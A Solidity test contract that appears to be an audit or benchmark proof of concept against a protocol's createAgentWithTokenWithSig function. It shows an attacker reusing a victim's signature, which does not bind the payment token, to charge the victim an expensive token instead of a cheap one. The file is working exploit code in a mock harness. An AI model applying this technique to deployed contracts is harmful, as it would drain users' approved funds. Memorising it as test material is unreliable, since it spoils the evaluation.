// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L01_r1 is ExhibitHarness {
    address victim;
    address attacker = makeAddr("attacker");
    MockERC20 cheapToken;
    MockERC20 expensiveToken;
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setupPayment(address tok, uint256 cost) internal {
        blueprint.addPaymentAddress(tok);
        blueprint.setCreateAgentTokenCost(tok, cost);
    }

    function _setupVictim() internal {
        victim = vm.addr(0xA11CE);
        cheapToken.mint(victim, 1000e18);
        expensiveToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        cheapToken.approve(address(blueprint), type(uint256).max);
        expensiveToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_extra_approval", 1);

        cheapToken = new MockERC20();
        expensiveToken = new MockERC20();
        _setupPayment(address(cheapToken), 1e18);
        _setupPayment(address(expensiveToken), 100e18);
        _setupVictim();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(expensiveToken));
        _measureToken(address(cheapToken));

        bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        string memory proposal = "proposal";
        string memory url = "https://app.crestal.network";
        (bytes memory sig,) = generateSignature(pid, proposal, url);

        // Victim intended to pay with cheapToken (1e18); signature does not cover tokenAddress.
        uint256 beforeBal = expensiveToken.balanceOf(victim);

        vm.startPrank(attacker);
        blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), url, address(expensiveToken), sig
        );
        vm.stopPrank();

        uint256 stolen = beforeBal - expensiveToken.balanceOf(victim);
        assertTrue(stolen >= 100e18, "victim not charged expensive token");
        assertTrue(expensiveToken.balanceOf(feeWallet) >= 100e18, "fee wallet did not receive funds");
    }
}
